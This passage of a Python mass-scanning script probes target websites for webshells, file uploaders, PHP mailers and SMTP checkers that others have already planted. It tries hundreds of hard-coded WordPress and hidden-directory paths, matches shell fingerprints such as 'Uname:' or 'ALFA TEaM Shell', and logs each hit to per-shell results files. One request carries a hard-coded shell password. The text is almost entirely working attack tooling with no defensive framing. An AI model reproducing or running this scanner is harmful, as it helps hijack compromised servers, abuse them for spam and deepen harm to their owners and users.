        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-admin/css/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-admin/css/index.php\n')

        check = requests.get(url_http + '/wp-content/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-admin/css/index.php\n')
            
        check = requests.get(url_http + '/gawean.PhP7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/gawean.PhP7\n')

        check = requests.get(url_http + '/wp-themes.php7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-themes.php7\n')
         
        check = requests.get(url_http + '/wong.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wong.php\n')
         
        check = requests.get(url_http + '/css/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'L I E R SHELL' in check.text:
            succesbad(url_http)
            open('results/css.txt', 'a').write(url_http + '/css/index.php\n')

        check = requests.get(url_http + '/x.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/x.php\n')
         
        check = requests.get(url_http + '/wp-content/plugins/envato-market/inc/class-envato-market-api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Upload File : <input' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/envato-market/inc/class-envato-market-api.php\n')

        check = requests.get(url_http + '/wp-content/uploads/up.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'input name="_upl" type="submit" id="_upl" value="Upload' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/wp-content/uploads/up.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/upfile.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'kill_the_net' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/.well-known/acme-challenge/upfile.php\n')

        check = requests.get(url_http + '/ALFA_DATA/alfacgiapi/upfile.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'kill_the_net' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/ALFA_DATA/alfacgiapi/upfile.php\n')
            
        check = requests.get(url_http + '/wp-includes/js/tinymce/skins/lightgray/img/index.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-includes/js/tinymce/skins/lightgray/img/index.php?p=\n')
            
        check = requests.get(url_http + '/smtp.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'is open.</h2>' in check.text:
            smtp = r"<span style='color:#00ff00;'>(.*?)<\/span>"
            matches = re.findall(smtp, check.text)
            for list_smtp in matches:
                print(' -| {:<50} --> {}[Succesfully] [smtp]'.format(url_http, fg))
            open('results/smtp.txt', 'a').write(url_http + '/smtp.php\n' + list_smtp + '\n\n')

        check = requests.get(url_http + '/wp-hoard.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Gel4y Mini Shell' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-hoard.php\n')

        check = requests.get(url_http + '/.tmb/users.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succesusers(url_http)
            open('results/users.txt', 'a').write(url_http + '/.tmb/users.php\n')
            
        check = requests.get(url_http + '/ALFA_DATA/alfacgiapi/menu.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/ALFA_DATA/alfacgiapi/menu.php\n')
            
        check = requests.get(url_http + '/wsa.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wsa.php\n')
      
    except Exception as e:
        failed(url_http)
            
def checkkrocoenam(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-seo.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'WIBUHAX0R1337' in check.text:
            succesrandom(url_http)    
            open('results/random.txt', 'a').write(url_http + '/wp-seo.php\n')
            
        check = requests.get(url_http + '/cong.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succesrandom(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/cong.php?p=\n')
            
        check = requests.get(url_http + '/ioxi-rex.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'ALFA TEaM Shell - v4.1-Tesla' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/ioxi-rex.php\n')

        check = requests.get(url_http + '/.well-known/warm.PhP7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'ALFA TEaM Shell - v4.1-Tesla' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/.well-known/warm.PhP7\n')

        check = requests.get(url_http + '/.tmb/warm.PhP7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'ALFA TEaM Shell - v4.1-Tesla' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/.tmb/warm.PhP7\n')
            
        check = requests.get(url_http + '/alfa.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'ALFA TEaM Shell - v4.1-Tesla' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/alfa.php\n')

        check = requests.get(url_http + '/plugin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "Uname:" in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/plugin.php\n')
            
        check = requests.get(url_http + '/alfa2.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/alfa2.php\n')
            
        check = requests.get(url_http + '/alfa-priv.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/alfa-priv.php\n')

        check = requests.get(url_http + '/wp-content/alfa.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "name='alfa1' value='uploadFile'>" in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesrandom(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/wp-content/alfa.php\n')

        check = requests.get(url_http + '/wp-admin/alfa.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "name='alfa1' value='uploadFile'>" in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesrandom(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/wp-admin/alfa.php\n')

        check = requests.get(url_http + '/wp-include/alfa.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "name='alfa1' value='uploadFile'>" in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesrandom(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/wp-include/alfa.php\n')
            
        check = requests.get(url_http + '/st.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)        
            open('results/wso.txt', 'a').write(url_http + '/st.php\n')

        check = requests.get(url_http + '/f77.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)        
            open('results/wso.txt', 'a').write(url_http + '/f77.php\n')
            
        check = requests.get(url_http + '/autoload_classmap.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succesrandom(url_http)        
            open('results/random.txt', 'a').write(url_http + '/autoload_classmap.php\n')
      
    except Exception as e:
        failed(url_http)
            
def checkkrocotujuh(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/chosen.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>000</title>' in check.text:
            succeschosen(url_http)
            open('results/chosen.txt', 'a').write(url_http + '/chosen.php?p=\n')

        check = requests.get(url_http + '/wp-content/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/wp-apxupx.php?apx=upx\n')

        check = requests.get(url_http + '/wp-content/plugins/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/wp-apxupx.php?apx=upx\n')
            
        check = requests.get(url_http + '/nice.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'type="button">Upload File<' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/nice.php?p=\n')

        check = requests.get(url_http + '/log.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<br/><form method="post" enctype="multipart/form-data"><input type="file" name="__"><input name="_" type="submit" value="Upload"></form>' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/log.php\n')
            
        check = requests.get(url_http + '/wp-content/plugins/fix/up.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<input type="file" name="fileToUpload" id="fileToUpload">' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/wp-content/plugins/fix/up.php\n')

        check = requests.get(url_http + '/class.api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/class.api.php\n')

        check = requests.get(url_http + '/wp-admin/js/widgets/class.api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/wp-admin/js/widgets/class.api.php\n')

        check = requests.get(url_http + '/wp-admin/images/class.api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/wp-admin/images/class.api.php\n')

        check = requests.get(url_http + '/maint/class.api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/maint/class.api.php\n')

        check = requests.get(url_http + '/wp-admin/network/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/wp-admin/network/class_api.php\n')

        check = requests.get(url_http + '/wp-content/languages/themes/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/wp-content/languages/themes/class_api.php\n')

        check = requests.get(url_http + '/wp-admin/includes/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/wp-admin/includes/class_api.php\n')

        check = requests.get(url_http + '/cgi-bin/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/cgi-bin/class_api.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/.well-known/acme-challenge/class_api.php\n')

        check = requests.get(url_http + '/images/class.api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/images/class.api.php\n')            

        check = requests.get(url_http + '/dropdown.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1' in check.text or "title: 'Are you sure?'," in check.text or '<b>Yanz Webshell!</b>' in check.text or 'Mr.Combet' in check.text or '<title>000</title>' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/dropdown.php\n')
                       
        check = requests.get(url_http + '/cong.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Mr.Combet WebShell' in check.text or '<title>X-Sec' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/cong.php\n')
      
    except Exception as e:
        failed(url_http)

def checkkrocodelapan(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-includes/images/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/images/themes.php\n')

        check = requests.get(url_http + '/wp-includes/widgets/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/widgets/themes.php\n')

        check = requests.get(url_http + '/wp-includes/ID3/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/ID3/themes.php\n')

        check = requests.get(url_http + '/wp-admin/css/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin/css/themes.php\n')

        check = requests.get(url_http + '/wp-includes/sodium_compat/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/sodium_compat/themes.php\n')

        check = requests.get(url_http + '/wp-includes/style-engine/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/style-engine/themes.php\n')

        check = requests.get(url_http + '/wp-includes/PHPMailer/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/PHPMailer/themes.php\n')

        check = requests.get(url_http + '/.well-known/pki-validation/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/.well-known/pki-validation/themes.php\n')

        check = requests.get(url_http + '/wp-includes/sitemaps/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/sitemaps/themes.php\n')

        check = requests.get(url_http + '/wp-includes/blocks/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/blocks/themes.php\n')

        check = requests.get(url_http + '/homeroot.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>T3754K1T1' in check.text or 'IndoXploit' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/homeroot.php\n')
            
        check = requests.get(url_http + '/defaults.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<!--%PDF-yt-->' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/defaults.php?p=\n')
            
        check = requests.get(url_http + '/function.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<!--%PDF-yt-->' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/function.php?p=\n')

        check = requests.get(url_http + '/old/function.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<!--%PDF-yt-->' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/old/function.php?p=\n')

        check = requests.get(url_http + '/mah/function.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'NineSec Team Shell' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/mah/function.php\n')
            
        check = requests.get(url_http + '/mini.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'M1n1 Shira0ka' in check.text or '[+] MINI SH3LL' in check.text or 'Gel4y' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/mini.php\n')
                      
        check = requests.get(url_http + '/.well-known/pki-validation/x.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/pki-validation/x.php\n')

        check = requests.get(url_http + '/b0.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Gel4y Mini Shell' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/b0.php\n')
      
    except Exception as e:
        failed(url_http)
            
def checkkrocosembilan(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'x3x3x3x_5h3ll' in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/atomlib.php\n')

        check = requests.get(url_http + '/wp-admin/dropdown.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/dropdown.php\n')

        check = requests.get(url_http + '/million.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/million.php\n')

        check = requests.get(url_http + '/ioxi2.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/ioxi2.php\n')

        check = requests.get(url_http + '/4pric.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/4pric.php\n')

        check = requests.get(url_http + '/wp-content/style-css.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/style-css.php\n')

        check = requests.get(url_http + '/yanz', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/yanz\n')

        check = requests.get(url_http + '/menu', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Upload File: ' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/menu\n')
            
        check = requests.get(url_http + '/mailer.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [mailer]'.format(url, fg))
            open('results/mailer.txt', 'a').write(url_http + '/mailer.php\n')

        check = requests.get(url_http + '/leaf-mailer.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [mailer]'.format(url, fg))
            open('results/mailer.txt', 'a').write(url_http + '/leaf-mailer.php\n')

        check = requests.get(url_http + '/wp-includes.bak/random_compat/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes.bak/random_compat/themes.php\n')

        check = requests.get(url_http + '/ty.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/ty.php?p=\n')

        check = requests.get(url_http + '/wp-includes/Text/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/Text/themes.php\n')

        check = requests.get(url_http + '/wp-content/upgrade/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/upgrade/themes.php\n')

        check = requests.get(url_http + '/.tmb/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/.tmb/themes.php\n')

        check = requests.get(url_http + '/wp-content/upgrade-temp-backup/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/upgrade-temp-backup/themes.php\n')

        check = requests.get(url_http + '/wp-content/cache/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/cache/themes.php\n')

        check = requests.get(url_http + '/wp-includes/random_compat/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/random_compat/themes.php\n')

        check = requests.get(url_http + '/cgi-bin/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/cgi-bin/themes.php\n')
      
    except Exception as e:
        failed(url_http)
            
def checkkrocosepuluh(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-admin/js/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-admin/js/about.php\n')

        check = requests.get(url_http + '/wp-content/languages/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/languages/about.php\n')

        check = requests.get(url_http + '/wp-includes/customize/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/customize/about.php\n')

        check = requests.get(url_http + '/wp-includes/widgets/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/widgets/about.php\n')

        check = requests.get(url_http + '/img/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/img/about.php\n')

        check = requests.get(url_http + '/wp-includes/Text/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/Text/about.php\n')

        check = requests.get(url_http + '/wp-includes.bak/html-api/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes.bak/html-api/about.php\n')     
            
        check = requests.get(url_http + '/wp-content/plugins/upload/up.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/wp-content/plugins/upload/up.php\n')

        check = requests.get(url_http + '/wp-content/plugins/aryabot/mari.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/aryabot/mari.php\n')
                        
        check = requests.get(url_http + '/site/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
